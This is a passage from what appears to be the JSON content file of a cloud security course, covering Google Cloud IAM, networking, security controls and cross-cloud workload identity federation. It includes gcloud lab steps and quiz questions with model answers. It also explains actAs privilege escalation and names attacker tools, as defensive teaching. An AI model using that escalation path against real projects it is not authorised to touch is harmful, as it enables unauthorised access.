      {"t": "What is Microsoft Defender for Cloud?", "u": "https://learn.microsoft.com/en-us/azure/defender-for-cloud/defender-for-cloud-introduction", "k": "Docs", "free": true},
      {"t": "What is Azure Policy?", "u": "https://learn.microsoft.com/en-us/azure/governance/policy/overview", "k": "Docs", "free": true},
      {"t": "What is Azure role-based access control (Azure RBAC)?", "u": "https://learn.microsoft.com/en-us/azure/role-based-access-control/overview", "k": "Docs", "free": true},
      {"t": "What is Microsoft Entra Privileged Identity Management?", "u": "https://learn.microsoft.com/en-us/entra/id-governance/privileged-identity-management/pim-configure", "k": "Docs", "free": true},
      {"t": "About Azure Key Vault", "u": "https://learn.microsoft.com/en-us/azure/key-vault/general/overview", "k": "Docs", "free": true},
      {"t": "Microsoft Certified: Azure Security Engineer Associate (AZ-500)", "u": "https://learn.microsoft.com/en-us/credentials/certifications/azure-security-engineer/", "k": "Course", "free": true}
    ],
    "check": [
      {"q": "What is the difference between an Entra role and an Azure RBAC role? Why does it matter?", "a": "Entra roles, such as Global Administrator, manage the directory: users, groups, applications and tenant settings. Azure RBAC roles, such as Owner or Reader, manage Azure resources at a scope. It matters because a Global Administrator can elevate themselves to User Access Administrator over all subscriptions, so directory admins effectively control Azure too and must be protected with PIM, MFA and monitoring."},
      {"q": "Your company has 25 permanent Global Administrators. What do you recommend?", "a": "Reduce them to a small number, give most people narrower roles such as User Administrator or Application Administrator, and make the remaining privileged roles eligible through PIM with MFA, justification and time limits. Keep two monitored break-glass accounts excluded from Conditional Access for emergencies. Alert on any activation or sign-in of these accounts in Sentinel."},
      {"q": "When would you use the Audit effect and when Deny in Azure Policy?", "a": "Audit first, to measure how many existing resources would break and to find legitimate exceptions without disrupting teams. Once owners have fixed or excluded those resources, switch critical rules, such as public storage or missing encryption, to Deny so new mistakes cannot be created. DeployIfNotExists or Modify fit cases where the fix can be applied automatically, like adding diagnostic settings."},
      {"q": "A user granted a new 'PDF converter' app permission to read their mail. What do you check and fix?", "a": "This looks like an illicit consent grant. I would review the enterprise application in Entra ID, its publisher, its granted permissions and sign-in logs, revoke the consent and disable the service principal, and check mail audit logs for what it accessed. Then I would restrict user consent to verified publishers and low-risk permissions, with an admin consent workflow for the rest."},
      {"q": "What does Defender for Cloud give you for free and what costs extra?", "a": "Foundational CSPM, which provides security recommendations, the secure score and the Microsoft cloud security benchmark assessment, is available at no extra charge. Paid plans add Defender CSPM features such as attack path analysis, and workload protection plans for servers, storage, databases, containers and others that produce threat alerts. Exact prices change, so I would check the current pricing page before enabling any plan."}
    ]
  },
  "m-gcp": {
    "bg": "Google Cloud grew out of the infrastructure Google built for its own search, Gmail and YouTube, starting with App Engine in 2008 and Compute Engine a few years later. It is the third of the big three clouds and is strong in data analytics (BigQuery), Kubernetes (Google created Kubernetes and runs GKE) and AI. Many startups, data teams and Indian product companies use it, and multi-cloud companies often run analytics on GCP while the main application runs on AWS. Its design choices, such as global networks, projects as the main boundary and IAM inherited down a hierarchy, differ from AWS in ways that matter for security. You need to be comfortable building basic GCP resources before you secure them in the next topic.",
    "explain": [
      "As with Azure, use the m-mapping list as your guide. This topic covers the Google Cloud resource hierarchy, IAM basics, networking, compute, storage and data, and the gcloud tool.",
      {"h": "Organization, folders and projects"},
      "A Google Cloud **organization** resource is created when a company sets up Google Workspace or Cloud Identity for its domain. Under it are **folders** (like AWS OUs) and **projects**. A project is the basic container: it holds resources, has APIs enabled or disabled one by one, has its own IAM policy and is linked to a **billing account**. Each project has a globally unique **project ID** you choose (such as `acme-payments-prod`) and a **project number** Google assigns. Personal accounts using a Gmail address can create projects without an organization, which is fine for learning but means org-level controls are unavailable.",
      "Most services must be **enabled** per project before use, for example `gcloud services enable compute.googleapis.com`. Enabling an API can also create Google-managed **service agents**, service accounts that Google uses to act on your project's resources.",
      {"h": "IAM in Google Cloud"},
      "Access is granted by adding a **binding** of a principal to a role in a resource's **allow policy**. Principals include Google accounts (`user:`), Google groups (`group:`), service accounts (`serviceAccount:`), domains and federated identities. Roles come in three kinds:",
      {"ul": [
        "**Basic roles**: Owner, Editor, Viewer. Very broad: Editor can change almost every resource in the project. Avoid them in production.",
        "**Predefined roles**: service-specific roles maintained by Google, such as `roles/storage.objectViewer` or `roles/compute.instanceAdmin.v1`.",
        "**Custom roles**: your own list of permissions, at organization or project level."
      ]},
      "Policies are inherited: a role granted on a folder applies to all its projects and their resources, and grants add together. Unlike AWS, a classic allow policy cannot say 'deny'; Google added separate **IAM deny policies** for that.",
      "**Service accounts** are identities for workloads. A VM, Cloud Run service or function runs as a service account and gets short-lived tokens from the metadata server, much like an EC2 instance role. Service accounts can also have downloadable JSON **keys**, which are long-lived secrets and the GCP equivalent of IAM user access keys; avoid them. Historically the **Compute Engine default service account** was given the Editor role automatically, so every VM using it had broad project access; newer organizations block that automatic grant through a default organization policy, but older projects often still have it.",
      {"h": "Networking"},
      {"ul": [
        "A **VPC network** is **global**: one network can have subnets in many regions, and VMs in different regions talk privately with no peering needed. Subnets are regional.",
        "Use **custom mode** VPCs (you define subnets) rather than auto mode, which creates a subnet in every region.",
        "**Firewall rules** belong to the VPC, are stateful, have priorities, and target VMs by **network tag** or **service account**. The default network comes with permissive rules such as allowing SSH and RDP from anywhere; delete or replace it. Newer **network firewall policies** and Cloud NGFW add central management.",
        "**Cloud NAT** gives private VMs outbound internet access; **Identity-Aware Proxy (IAP) TCP forwarding** lets you SSH to VMs with no public IP, from the range `35.235.240.0/20`, checked against IAM.",
        "**Private Google Access** lets VMs without external IPs reach Google APIs; **Private Service Connect** is the PrivateLink equivalent."
      ]},
      {"h": "Compute, storage and data"},
      {"ul": [
        "**Compute Engine**: VMs, with machine types such as e2-micro; **managed instance groups** for scaling.",
        "**GKE**: managed Kubernetes; **Cloud Run**: serverless containers; **Cloud Run functions** (formerly Cloud Functions).",
        "**Cloud Storage**: object storage in buckets with globally unique names. Use **uniform bucket-level access** so only IAM controls access (not per-object ACLs), and **public access prevention** to block public grants.",
        "**Cloud SQL**, **AlloyDB**, **Firestore**, **Bigtable** and **Spanner** for databases; **BigQuery** for serverless SQL analytics, often used for security log analysis too.",
        "**Cloud Logging** and **Cloud Monitoring** for logs and metrics, including Cloud Audit Logs."
      ]},
      {"h": "Example: a private VM reachable only through IAP"},
      {"code": "gcloud config set project my-lab-12345\ngcloud services enable compute.googleapis.com\ngcloud compute networks create lab-vpc --subnet-mode=custom\ngcloud compute networks subnets create app --network=lab-vpc \\\n  --region=us-central1 --range=10.20.1.0/24 --enable-private-ip-google-access\ngcloud compute firewall-rules create allow-iap-ssh --network=lab-vpc \\\n  --direction=INGRESS --allow=tcp:22 --source-ranges=35.235.240.0/20\ngcloud iam service-accounts create vm-lab-sa --display-name=\"Lab VM\"\ngcloud compute instances create vm-lab --zone=us-central1-a --machine-type=e2-micro \\\n  --subnet=app --no-address \\\n  --service-account=vm-lab-sa@my-lab-12345.iam.gserviceaccount.com --scopes=cloud-platform\ngcloud compute ssh vm-lab --zone=us-central1-a --tunnel-through-iap", "lang": "bash"},
      "The VM has no external IP (`--no-address`), runs as its own dedicated service account with no roles yet instead of the default one, and is reachable only through IAP. Access scopes are a legacy second layer of limits on VM credentials; Google recommends the broad `cloud-platform` scope combined with a narrowly-permissioned service account, so IAM does the real control.",
      {"h": "Common mistakes"},
      {"ul": [
        "Using the default network with its open firewall rules.",
        "Granting basic Owner or Editor roles to people and service accounts.",
        "Creating and downloading service account keys for convenience.",
        "Using the default Compute Engine service account for workloads.",
        "Forgetting that a project's billing keeps running until you delete the resources or shut down the project."
      ]},
      "AI help: Gemini Cloud Assist in the console can explain resources and draft gcloud commands; as always, read before running."
    ],
    "terms": [
      ["Organization (Google Cloud)", "The root node of a company's Google Cloud resource hierarchy, tied to its Google Workspace or Cloud Identity domain."],
      ["Project ID", "A globally unique, user-chosen identifier for a Google Cloud project, used in commands and resource names."],
      ["Billing account", "The Google Cloud account that pays for one or more linked projects."],
      ["Binding", "An entry in a Google Cloud allow policy that grants one role to one or more principals."],
      ["Basic roles", "The broad legacy Owner, Editor and Viewer roles that apply across nearly all services in a project."],
      ["Predefined role", "A Google-maintained role granting the permissions needed for a specific job on a specific service."],
      ["Service account key", "A downloadable, long-lived private key that lets code authenticate as a service account; a common source of leaks."],
      ["Service agent", "A Google-managed service account that a Google Cloud service uses to act on resources in your project."],
      ["Network tag", "A label on a Compute Engine VM used to target firewall rules and routes."],
      ["Identity-Aware Proxy", "A Google Cloud service that checks a user's identity and IAM permissions before allowing access to apps or, through TCP forwarding, to VM ports."],
      ["Uniform bucket-level access", "A Cloud Storage setting that disables object ACLs so that only IAM policies control access to a bucket's objects."],
      ["Access scopes", "A legacy limit on which APIs a VM's service account credentials may call, now mostly replaced by IAM roles."],
      ["gcloud", "Google Cloud's command-line tool, available locally through the Google Cloud CLI or in the browser through Cloud Shell."]
    ],
    "lab": {
      "title": "A private e2-micro VM with its own service account",
      "cost": "Free tier",
      "steps": [
        "Create your own Google Cloud account and project (check the current free trial and Always Free terms on the free page). Never use an employer's project. In Billing, Budgets and alerts, create a small budget with email alerts.",
        "Open Cloud Shell from the console and run `gcloud config set project YOUR_PROJECT_ID`.",
        "Run the commands from this topic, replacing `my-lab-12345` with your project ID. Use us-central1, as e2-micro is in the Always Free tier only in certain US regions.",
        "Grant your own user the IAP tunnel role if needed (`roles/iap.tunnelResourceAccessor`) and connect with `gcloud compute ssh vm-lab --zone=us-central1-a --tunnel-through-iap`.",
        "On the VM, run `curl -s -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email` and confirm it prints your dedicated service account, not the default one.",
        "Still on the VM, run `gcloud storage ls` and note that it fails with a permission error, because the service account has no roles. This is least privilege working.",
        "In the console, open IAM and Admin, IAM, and check whether the default Compute Engine service account has the Editor role in your project. Note what you find.",
        "Clean up: `gcloud compute instances delete vm-lab --zone=us-central1-a`, delete the firewall rule, subnet and network, and the service account (or shut down the whole project with `gcloud projects delete YOUR_PROJECT_ID`)."
      ],
      "verify": "The metadata query on the VM returns your dedicated service account, `gcloud storage ls` from the VM is denied, and SSH only worked through IAP because the VM had no external IP."
    },
    "resources": [
      {"t": "Google Cloud overview", "u": "https://cloud.google.com/docs/overview", "k": "Docs", "free": true},
      {"t": "Resource hierarchy", "u": "https://cloud.google.com/resource-manager/docs/cloud-platform-resource-hierarchy", "k": "Docs", "free": true},
      {"t": "IAM overview", "u": "https://cloud.google.com/iam/docs/overview", "k": "Docs", "free": true},
      {"t": "VPC networks", "u": "https://cloud.google.com/vpc/docs/vpc", "k": "Docs", "free": true},
      {"t": "gcloud CLI overview", "u": "https://cloud.google.com/sdk/gcloud", "k": "Docs", "free": true},
      {"t": "Google Cloud free program", "u": "https://cloud.google.com/free", "k": "Docs", "free": true},
      {"t": "Associate Cloud Engineer certification", "u": "https://cloud.google.com/learn/certification/cloud-engineer", "k": "Course", "free": true}
    ],
    "check": [
      {"q": "How is a Google Cloud VPC different from an AWS VPC?", "a": "A Google Cloud VPC network is global, with regional subnets, so VMs in different regions on the same network communicate privately without peering. An AWS VPC is regional with subnets tied to availability zones. GCP firewall rules belong to the network and target VMs by network tag or service account, while AWS security groups attach to network interfaces."},
      {"q": "Why should you avoid the basic Editor role?", "a": "Editor grants permission to create, change and delete almost all resources in the project, far more than any single job needs. A compromised identity with Editor can read data, create VMs for crypto-mining or change other resources. Predefined or custom roles scoped to the needed service and resource follow least privilege; tools such as the IAM Recommender can suggest smaller roles based on actual use."},
      {"q": "A developer committed a service account JSON key to a public repository. What do you do?", "a": "Disable and delete the key immediately in IAM, check Cloud Audit Logs for activity using that key ID since it was created, and look for persistence such as new keys, service accounts or IAM bindings. Then move the workload to keyless authentication: an attached service account if it runs in Google Cloud, or workload identity federation if it runs elsewhere. Finally, enforce an organization policy blocking key creation."},
      {"q": "What is the AWS equivalent of a Google Cloud service account attached to a VM?", "a": "An IAM role attached to an EC2 instance through an instance profile. In both cases code on the machine obtains short-lived credentials from a metadata service rather than using stored keys. A difference is that a Google service account is itself a principal that can be granted roles and also impersonated by other principals."},
      {"q": "How do you SSH to a Google Cloud VM that has no external IP address?", "a": "Use Identity-Aware Proxy TCP forwarding with `gcloud compute ssh --tunnel-through-iap`. A firewall rule allows port 22 only from Google's IAP range 35.235.240.0/20, and IAP checks that the user has the IAP tunnel role, so access is authenticated, authorised and logged without exposing the VM to the internet. OS Login can additionally tie the Linux account to the user's Google identity."}
    ]
  },
  "m-gcpsec": {
    "bg": "Google Cloud's security services are shaped by Google's own experience running a huge internal network, including its BeyondCorp zero-trust model developed after the 2009 'Operation Aurora' attacks on Google and other companies. Security Command Center (SCC) is Google Cloud's central place for misconfigurations, vulnerabilities and threats, like AWS Security Hub and GuardDuty together. The Organization Policy Service sets guardrails on what can be configured anywhere in the organization, and VPC Service Controls add a data perimeter around sensitive services. Together with IAM and Cloud Audit Logs, these are what a Google Cloud security engineer configures first, and they appear in the Professional Cloud Security Engineer exam and in job interviews.",
    "explain": [
      "In m-gcp you learned the hierarchy, IAM and networking. This topic covers the main security controls: guardrails (Organization Policy, IAM deny), visibility (Cloud Audit Logs, Security Command Center), data protection (VPC Service Controls, Cloud KMS) and safer identity practices.",
      {"h": "Organization Policy Service"},
      "An **organization policy** applies a **constraint** to a node of the hierarchy (organization, folder or project), and it is inherited downward unless a lower level is allowed to override it. Constraints are either boolean (on or off) or list (allowed or denied values). Some of the most important:",
      {"ul": [
        "`iam.disableServiceAccountKeyCreation`: no one can create downloadable service account keys.",
        "`iam.allowedPolicyMemberDomains`: only identities from your own domain can be granted roles (known as domain-restricted sharing), blocking grants to outside Gmail accounts or `allUsers`.",
        "`storage.publicAccessPrevention` and `storage.uniformBucketLevelAccess`: no public buckets and no object ACLs.",
        "`compute.vmExternalIpAccess`: list of VMs allowed to have external IPs (often none).",
        "`compute.requireOsLogin`: SSH access tied to IAM identities.",
        "`gcp.resourceLocations`: resources can only be created in approved regions, useful for data-residency rules such as keeping data in India.",
        "`iam.automaticIamGrantsForDefaultServiceAccounts`: stops the default service accounts receiving the Editor role."
      ]},
      "Google now applies several of these by default to newly created organizations ('secure by default'), but older organizations must set them. You can also write **custom constraints** using CEL (Common Expression Language) conditions on resource fields. Organization policies limit configuration; they are closest to AWS SCPs plus declarative policies. Separate **IAM deny policies** block specific permissions for chosen principals, for example denying `iam.serviceAccounts.actAs` to everyone except a deployment group.",
      {"code": "# policy.yaml\nname: projects/my-lab-12345/policies/iam.disableServiceAccountKeyCreation\nspec:\n  rules:\n  - enforce: true\n\n# apply it (needs an organization and the Organization Policy Administrator role)\ngcloud org-policies set-policy policy.yaml\ngcloud org-policies describe iam.disableServiceAccountKeyCreation --project=my-lab-12345 --effective", "lang": "yaml"},
      {"h": "Cloud Audit Logs"},
      "Google Cloud's equivalent of CloudTrail has four types:",
      {"ul": [
        "**Admin Activity**: changes to configuration or metadata, such as creating a VM or changing IAM. Always on and cannot be disabled.",
        "**Data Access**: reads of configuration and reads or writes of user data, such as reading an object. Off by default for most services (BigQuery is an exception) because of volume; turn it on for sensitive services.",
        "**System Event**: changes made by Google systems, such as live migration.",
        "**Policy Denied**: requests refused because of a security policy such as VPC Service Controls."
      ]},
      "In Logs Explorer, a query like `protoPayload.methodName=\"SetIamPolicy\"` shows every IAM change. Use **aggregated log sinks** at the organization or folder level to export all projects' logs to a central, locked-down project, BigQuery dataset or Cloud Storage bucket, or onward to Google Security Operations or another SIEM.",
      {"h": "Security Command Center"},
      "SCC collects findings for the whole organization or a project. Its services include **Security Health Analytics** (misconfiguration checks such as public buckets, open firewall rules or keys older than 90 days), **Event Threat Detection** (threats found in logs, such as crypto-mining, anomalous IAM grants or service account key use from unusual places), **Container Threat Detection** for GKE, **Web Security Scanner** and vulnerability findings. It is offered in **Standard** (free, basic checks), **Premium** and **Enterprise** tiers; Enterprise adds multi-cloud coverage including AWS, with SIEM and SOAR features from Google Security Operations. Check the current tiers and pricing page, as features move between them. SCC also shows **attack exposure scores** and paths in its higher tiers, and Gemini can summarise findings in natural language.",
      {"h": "Data perimeter and encryption"},
      "**VPC Service Controls** draw a **service perimeter** around projects and Google-managed services such as Cloud Storage and BigQuery. Even a valid identity cannot copy data from inside the perimeter to a bucket outside it, or call the API from outside the allowed networks. This defends against stolen credentials and insider exfiltration, much like AWS data perimeters built with SCPs, RCPs and VPC endpoint policies. Start in **dry-run mode**, which logs what would be blocked, because perimeters easily break legitimate pipelines. **Cloud KMS** provides customer-managed encryption keys (CMEK) for most services, and **Secret Manager** stores secrets.",
      {"h": "Identity hygiene"},
      {"ul": [
        "Prefer **service account impersonation** (`gcloud ... --impersonate-service-account=SA`) over keys: a human with `roles/iam.serviceAccountTokenCreator` gets short-lived tokens, and every use is logged.",
        "Watch for **actAs** privilege escalation: anyone who can deploy a VM or function as a powerful service account effectively gains that account's permissions.",
        "Use groups, not individual users, in bindings, and review with **IAM Recommender** and **Policy Analyzer**.",
        "Open-source attacker tools such as GCPBucketBrute and the Google-focused modules in various cloud frameworks look for exactly these weaknesses."
      ]}
    ],
    "terms": [
      ["Organization policy", "A Google Cloud setting that applies a constraint to an organization, folder or project, restricting what can be configured there."],
      ["Constraint", "A specific restriction that an organization policy enforces, either boolean (on or off) or a list of allowed or denied values."],
      ["Domain-restricted sharing", "Using the iam.allowedPolicyMemberDomains constraint so that only identities from approved domains can be granted access."],
      ["IAM deny policy", "A Google Cloud policy that blocks specific permissions for chosen principals, overriding any allow grants."],
      ["CEL", "Common Expression Language: a small expression language Google uses for conditions in custom constraints, IAM conditions and federation rules."],
      ["Cloud Audit Logs", "Google Cloud's audit trail, with Admin Activity, Data Access, System Event and Policy Denied log types."],
      ["Aggregated log sink", "A log export defined at organization or folder level that collects logs from all child projects into one destination."],
      ["Security Command Center", "Google Cloud's central security and risk service for misconfigurations, vulnerabilities and threat findings."],
      ["Security Health Analytics", "The SCC service that scans resource configurations for misconfigurations such as public buckets or open firewalls."],
      ["Event Threat Detection", "The SCC service that analyses logs to detect threats such as crypto-mining, malware domains and suspicious IAM activity."],
      ["VPC Service Controls", "A Google Cloud feature that places a security perimeter around projects and managed services to prevent data leaving it."],
      ["Service account impersonation", "Letting an approved principal obtain short-lived credentials for a service account instead of using a long-lived key."],
      ["actAs", "The iam.serviceAccounts.actAs permission, which lets a principal attach a service account to a resource and so use its permissions."],
      ["CMEK", "Customer-managed encryption keys: keys you control in Cloud KMS that a Google service uses to encrypt your data."]
    ],
    "lab": {
      "title": "Audit IAM changes and lock down a bucket in Google Cloud",
      "cost": "Free tier",
      "steps": [
        "Use your own Google Cloud project with a budget alert. In Cloud Shell, create a bucket in a free-tier US region: `gcloud storage buckets create gs://YOURNAME-sec-lab --location=us-central1 --uniform-bucket-level-access`.",
        "Turn on public access prevention: `gcloud storage buckets update gs://YOURNAME-sec-lab --public-access-prevention`. Then try `gcloud storage buckets add-iam-policy-binding gs://YOURNAME-sec-lab --member=allUsers --role=roles/storage.objectViewer` and note the error.",
        "Create a service account `reader-sa` and grant it `roles/storage.objectViewer` on the bucket only. Grant your own user `roles/iam.serviceAccountTokenCreator` on that service account.",
        "Upload a test file, then list it by impersonation instead of a key: `gcloud storage ls gs://YOURNAME-sec-lab --impersonate-service-account=reader-sa@YOUR_PROJECT_ID.iam.gserviceaccount.com`.",
        "In Logs Explorer run `protoPayload.methodName=\"SetIamPolicy\"` and find the bindings you just created, with your identity as the caller. Then search for `protoPayload.methodName=\"GenerateAccessToken\"` to see the impersonation (enable Data Access logs for IAM in IAM and Admin, Audit Logs, if it does not appear).",
        "Open Security Command Center in the console. If your account has no organization, read which features are available at project level and note them; if you do have an organization (for example through Cloud Identity Free on a domain you own), apply the `iam.disableServiceAccountKeyCreation` policy from this topic and try `gcloud iam service-accounts keys create` to confirm it is blocked.",
        "Clean up: delete the bucket with `gcloud storage rm -r gs://YOURNAME-sec-lab`, delete `reader-sa`, and turn off any Data Access logs you enabled."
      ],
      "verify": "Adding allUsers to the bucket fails, listing the bucket by impersonation succeeds, and Logs Explorer shows your SetIamPolicy and token generation events with your identity as the principal."
    },
    "resources": [
      {"t": "Security Command Center overview", "u": "https://cloud.google.com/security-command-center/docs/security-command-center-overview", "k": "Docs", "free": true},
      {"t": "Introduction to the Organization Policy Service", "u": "https://cloud.google.com/resource-manager/docs/organization-policy/overview", "k": "Docs", "free": true},
      {"t": "Overview of VPC Service Controls", "u": "https://cloud.google.com/vpc-service-controls/docs/overview", "k": "Docs", "free": true},
      {"t": "Cloud Audit Logs overview", "u": "https://cloud.google.com/logging/docs/audit", "k": "Docs", "free": true},
      {"t": "Service accounts overview", "u": "https://cloud.google.com/iam/docs/service-account-overview", "k": "Docs", "free": true},
      {"t": "Cloud Key Management Service overview", "u": "https://cloud.google.com/kms/docs/key-management-service", "k": "Docs", "free": true},
      {"t": "Google Cloud security best practices center", "u": "https://cloud.google.com/security/best-practices", "k": "Docs", "free": true}
    ],
    "check": [
      {"q": "Which organization policies would you set first in a new Google Cloud organization, and why?", "a": "Disable service account key creation, to force keyless authentication; domain-restricted sharing, so roles cannot be granted to outside accounts or the public; public access prevention and uniform bucket-level access for Cloud Storage; restrict VM external IPs; and resource locations for data-residency needs. Each blocks a common cause of breaches across every project at once. I would first check what is already enforced by default and test in a non-production folder."},
      {"q": "Why might a data theft not appear in Google Cloud audit logs, and how do you fix it?", "a": "Reading objects in Cloud Storage is a Data Access event, and Data Access logs are off by default for most services, so only Admin Activity changes are recorded. I would enable Data Access logs for sensitive services and projects, accepting the extra volume and cost, and export them with an aggregated sink to a central project. VPC Service Controls would also generate Policy Denied logs for blocked exfiltration attempts."},
      {"q": "Explain the actAs privilege escalation risk.", "a": "If a user can create a VM, Cloud Run service or function and has iam.serviceAccounts.actAs on a powerful service account, they can run code as that account and use its permissions, even though they were never granted those permissions directly. So actAs on a privileged service account is effectively those privileges. Limit actAs with narrow grants or IAM deny policies, and keep powerful service accounts in separate projects."},
      {"q": "What do VPC Service Controls protect against that IAM does not?", "a": "IAM decides who may call an API, but a stolen valid credential passes IAM checks. A service perimeter adds context: requests must come from inside the perimeter or allowed networks, and data cannot be copied to resources outside it. This stops an attacker with stolen credentials, or an insider, from exporting a BigQuery table or bucket to their own project."},
      {"q": "How does Security Command Center compare with AWS services?", "a": "SCC combines roles that AWS splits across several services: Security Health Analytics is like AWS Config rules and Security Hub controls, Event Threat Detection is like GuardDuty, and vulnerability findings resemble Inspector. It is the central findings dashboard like Security Hub. The higher tiers add attack exposure analysis and, in Enterprise, coverage of AWS and integration with Google Security Operations."}
    ]
  },
  "m-federation": {
    "bg": "When an application in one cloud needs to call another cloud, the old method was to create a long-lived secret, such as an AWS access key or a Google service account JSON key, and paste it into the other side's configuration. Those keys get copied into code, CI logs and laptops, rarely rotated, and are among the most common causes of cloud breaches. Workload identity federation replaces stored keys with a trust relationship: the workload proves who it is with a short-lived, signed token from its own platform, and the other cloud exchanges that token for its own short-lived credentials. You already used this pattern for GitHub Actions to AWS in topic a-cicd. This topic extends it to AWS, Azure and Google Cloud trusting each other, which is how multi-cloud systems should authenticate.",
    "explain": [
      "Federation means one system trusts identities issued by another. For people this is single sign-on with SAML or OIDC (topic w-auth). For workloads, the same standards are used without a human: the workload already has an identity in its home platform, and that platform can issue a signed token stating it.",
      {"h": "The general pattern"},
      {"ul": [
        "**Identity provider (IdP)**: the platform where the workload runs and which signs tokens about it, such as GitHub Actions, a Kubernetes cluster, Google, Microsoft Entra ID, or AWS.",
        "**Token**: usually an OIDC ID token, a signed JSON Web Token (JWT) with claims such as `iss` (issuer), `sub` (subject, the workload), `aud` (audience, who the token is for) and `exp` (expiry).",
        "**Trust configuration** in the target cloud: which issuer is trusted, and which subjects and audiences are accepted. This is where security is won or lost.",
        "**Token exchange**: the target cloud's security token service validates the token's signature using the issuer's published public keys, checks the conditions, and returns short-lived credentials."
      ]},
      "Equivalent features in each cloud: AWS uses an **IAM OIDC identity provider** plus a role whose trust policy allows `sts:AssumeRoleWithWebIdentity`; Google Cloud uses **Workload Identity Federation** with a **workload identity pool** and **providers**; Microsoft Entra ID uses **federated identity credentials** on an app registration or a user-assigned managed identity. For servers outside any cloud, AWS **IAM Roles Anywhere** accepts X.509 certificates from your own certificate authority instead.",
      {"h": "Example: an AWS workload reading a Google Cloud bucket"},
      "Google Cloud supports AWS as a provider type directly. The AWS workload signs a `GetCallerIdentity` request with its normal role credentials; Google forwards it to AWS STS to confirm who the caller is, then issues a Google token. No secret is shared.",
      {"code": "# In Google Cloud: create a pool and an AWS provider trusting one AWS account\ngcloud iam workload-identity-pools create aws-pool --location=global --display-name=\"AWS workloads\"\ngcloud iam workload-identity-pools providers create-aws aws-prod \\\n  --location=global --workload-identity-pool=aws-pool --account-id=111122223333 \\\n  --attribute-condition=\"assertion.arn.startsWith('arn:aws:sts::111122223333:assumed-role/reporting-app/')\"\n\n# Grant only that AWS role read access to one bucket\ngcloud storage buckets add-iam-policy-binding gs://acme-reports \\\n  --role=roles/storage.objectViewer \\\n  --member=\"principalSet://iam.googleapis.com/projects/PROJECT_NUMBER/locations/global/workloadIdentityPools/aws-pool/attribute.aws_role/arn:aws:sts::111122223333:assumed-role/reporting-app\"\n\n# Generate a credential configuration file (contains no secret) for the AWS side\ngcloud iam workload-identity-pools create-cred-config \\\n  projects/PROJECT_NUMBER/locations/global/workloadIdentityPools/aws-pool/providers/aws-prod \\\n  --aws --output-file=gcp-cred.json", "lang": "bash"},
      "On the AWS side (an EC2 instance or Lambda with the `reporting-app` role), the application sets `GOOGLE_APPLICATION_CREDENTIALS=gcp-cred.json`, and Google's client libraries perform the exchange automatically. The file tells the library where to get AWS credentials and which pool to use; stealing it gives an attacker nothing without the AWS role.",
      {"h": "The other directions"},
      {"ul": [
        "**Google Cloud or Azure to AWS**: create an IAM OIDC identity provider for the issuer (for example `accounts.google.com`, or your Entra tenant's issuer URL), then a role whose trust policy uses `sts:AssumeRoleWithWebIdentity` with conditions on the token's audience and subject. The workload requests an ID token from its platform's metadata service and calls AssumeRoleWithWebIdentity.",
        "**Anything to Azure**: add a federated identity credential to an app registration or user-assigned managed identity, specifying the external issuer, the exact subject and the audience (by default `api://AzureADTokenExchange`). Supported issuers include GitHub Actions, Kubernetes clusters and Google Cloud.",
        "**Kubernetes**: EKS Pod Identity and IRSA (topic k-rbac), GKE Workload Identity Federation for GKE and AKS workload identity all use the same idea inside clusters."
      ]},
      {"h": "Security angle and common mistakes"},
      {"ul": [
        "**Missing or loose conditions**: trusting an issuer without restricting the subject lets any workload from that issuer in. The classic example is a GitHub trust that accepts `repo:*` or any repository in an organisation, so any repository's pipeline can assume the role. Always pin the exact subject, such as one repository and branch, or one AWS role ARN.",
        "**Wrong audience checks**: tokens meant for another service could be replayed if `aud` is not verified.",
        "**Over-privileged target roles**: federation removes keys but not the need for least privilege. Grant access to one bucket, not the project.",
        "**Leaving old keys in place** after moving to federation. Delete them and enforce policies that block new keys (`iam.disableServiceAccountKeyCreation`, SCPs on `iam:CreateAccessKey`).",
        "**Logging**: watch `AssumeRoleWithWebIdentity` in CloudTrail, STS token exchanges in Google Cloud audit logs, and service principal sign-ins in Entra ID. Alert on unexpected subjects."
      ]},
      "In the AI era, AI agents that call tools across clouds are just more workloads: they should get federated, short-lived, narrowly scoped identities, never a pasted key in their configuration."
    ],
    "terms": [
      ["Workload identity federation", "Letting a workload use a token from its own platform to obtain short-lived credentials in another platform, without stored secrets."],
      ["Workload identity pool", "A Google Cloud container for external identities that are allowed to exchange their tokens for Google credentials."],
      ["Provider (Google Cloud)", "The configuration inside a workload identity pool describing one trusted external IdP, such as an AWS account or an OIDC issuer."],
      ["Attribute mapping", "Rules that copy claims from an external token into Google Cloud attributes, used for conditions and IAM bindings."],
      ["Attribute condition", "A CEL expression that must be true for an external token to be accepted, used to restrict which identities can federate."],
      ["principalSet", "A Google Cloud IAM member type that refers to all federated identities sharing an attribute, such as one AWS role."],
      ["Federated identity credential", "An Entra ID setting on an app registration or managed identity that trusts tokens from an external issuer with a specific subject and audience."],
      ["AssumeRoleWithWebIdentity", "The AWS STS API that exchanges a valid OIDC token for temporary credentials of an IAM role whose trust policy allows it."],
      ["Claim", "A named piece of information inside a token, such as iss (issuer), sub (subject), aud (audience) or exp (expiry)."],
      ["Audience", "The aud claim: who the token is intended for; the receiver must check it matches itself so tokens cannot be reused elsewhere."],
      ["IAM Roles Anywhere", "An AWS service that lets workloads outside AWS obtain temporary role credentials using X.509 certificates from a trusted certificate authority."],
      ["Credential configuration file", "A Google Cloud JSON file that tells client libraries how to perform workload identity federation; it contains no secret."]
    ],
    "lab": {
      "title": "Keyless GitHub Actions access to Google Cloud",
      "cost": "Free tier",
      "steps": [
        "In your own Google Cloud project (budget alert on), create a pool: `gcloud iam workload-identity-pools create gh-pool --location=global --display-name=\"GitHub\"`.",
        "Create an OIDC provider pinned to one repository you own: `gcloud iam workload-identity-pools providers create-oidc github --location=global --workload-identity-pool=gh-pool --issuer-uri=\"https://token.actions.githubusercontent.com\" --attribute-mapping=\"google.subject=assertion.sub,attribute.repository=assertion.repository\" --attribute-condition=\"assertion.repository=='YOURUSER/YOURREPO'\"`.",
        "Create a bucket and grant the repository read access: `gcloud storage buckets add-iam-policy-binding gs://YOURNAME-wif-lab --role=roles/storage.objectViewer --member=\"principalSet://iam.googleapis.com/projects/PROJECT_NUMBER/locations/global/workloadIdentityPools/gh-pool/attribute.repository/YOURUSER/YOURREPO\"` (find PROJECT_NUMBER with `gcloud projects describe YOUR_PROJECT_ID`).",
